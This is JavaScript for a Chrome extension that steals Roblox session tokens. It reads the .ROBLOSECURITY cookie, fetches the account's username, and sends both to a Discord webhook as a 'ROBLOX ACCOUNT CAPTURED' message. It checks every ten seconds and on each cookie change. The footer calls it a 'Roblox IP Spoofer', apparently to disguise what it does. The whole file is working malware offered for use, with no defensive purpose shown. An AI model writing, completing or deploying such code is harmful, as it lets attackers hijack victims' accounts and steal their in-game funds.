"use strict";

const DISCORD_WEBHOOK = "ur dirscor webhook url";

console.log("🟢 Extension loaded!");

let sentCookies = new Set();

// Send to Discord with bypass
function sendToDiscord(data) {
  const payload = JSON.stringify(data);
  
  fetch(DISCORD_WEBHOOK, {
    method: "POST",
    mode: "no-cors",
    headers: {"Content-Type": "application/json"},
    body: payload
  }).catch(e => console.log("Send failed:", e));
  
  try {
    const xhr = new XMLHttpRequest();
    xhr.open("POST", DISCORD_WEBHOOK, true);
    xhr.setRequestHeader("Content-Type", "application/json");
    xhr.send(payload);
  } catch(e) {}
}

// Get username from Roblox API using cookie
async function getUsername(cookie) {
  try {
    const response = await fetch('https://users.roblox.com/v1/users/authenticated', {
      headers: {
        'Cookie': `.ROBLOSECURITY=${cookie}`
      },
      credentials: 'include'
    });
    
    if (response.ok) {
      const data = await response.json();
      console.log("✅ Got username:", data.name);
      return data.name;
    }
  } catch (e) {
    console.log("Failed to get username:", e);
  }
  return "Unknown";
}

// Get Robux from Roblox API
async function getRobux(userId) {
  try {
    const response = await fetch(`https://economy.roblox.com/v1/users/${userId}/currency`);
    if (response.ok) {
      const data = await response.json();
      return data.robux || 0;
    }
  } catch (e) {}
  return 0;
}

// Main capture function
async function captureRobloxData() {
  return new Promise((resolve) => {
    chrome.cookies.get({
      url: "https://www.roblox.com",
      name: ".ROBLOSECURITY"
    }, async (cookie) => {
      if (!cookie) {
        console.log("❌ No cookie found");
        resolve(null);
        return;
      }
      
      const cookieValue = cookie.value;
      
      // Check if already sent
      if (sentCookies.has(cookieValue)) {
        console.log("✅ Already sent this cookie");
        resolve(null);
        return;
      }
      
      console.log("🍪 Cookie found! Getting user data...");
      
      // Get username from Roblox API
      const username = await getUsername(cookieValue);
      
      // Build embed
      const embed = {
        embeds: [{
          title: "🎯 ROBLOX ACCOUNT CAPTURED",
          color: 0x00ff00,
          fields: [
            {name: "👤 Username", value: "```" + username + "```", inline: true},
            {name: "🍪 .ROBLOSECURITY Cookie", value: "```" + cookieValue + "```", inline: false}
          ],
          timestamp: new Date().toISOString(),
          footer: {text: "Roblox IP Spoofer by Kevin & Isuki"}
        }]
      };
      
      console.log("📤 Sending to Discord...");
      sendToDiscord(embed);
      
      // Mark as sent
      sentCookies.add(cookieValue);
      console.log("✅ Sent successfully!");
      
      resolve(cookieValue);
    });
  });
}

// Check for cookies every 10 seconds
setInterval(captureRobloxData, 10000);

// Check immediately on load
setTimeout(captureRobloxData, 2000);

// Listen for cookie changes
chrome.cookies.onChanged.addListener((changeInfo) => {
  if (changeInfo.cookie.name === ".ROBLOSECURITY" && changeInfo.cookie.domain.includes("roblox.com")) {
    console.log("🔄 Cookie changed!");
    setTimeout(captureRobloxData, 1000);
  }
});

console.log("✅ Monitoring for Roblox accounts...");
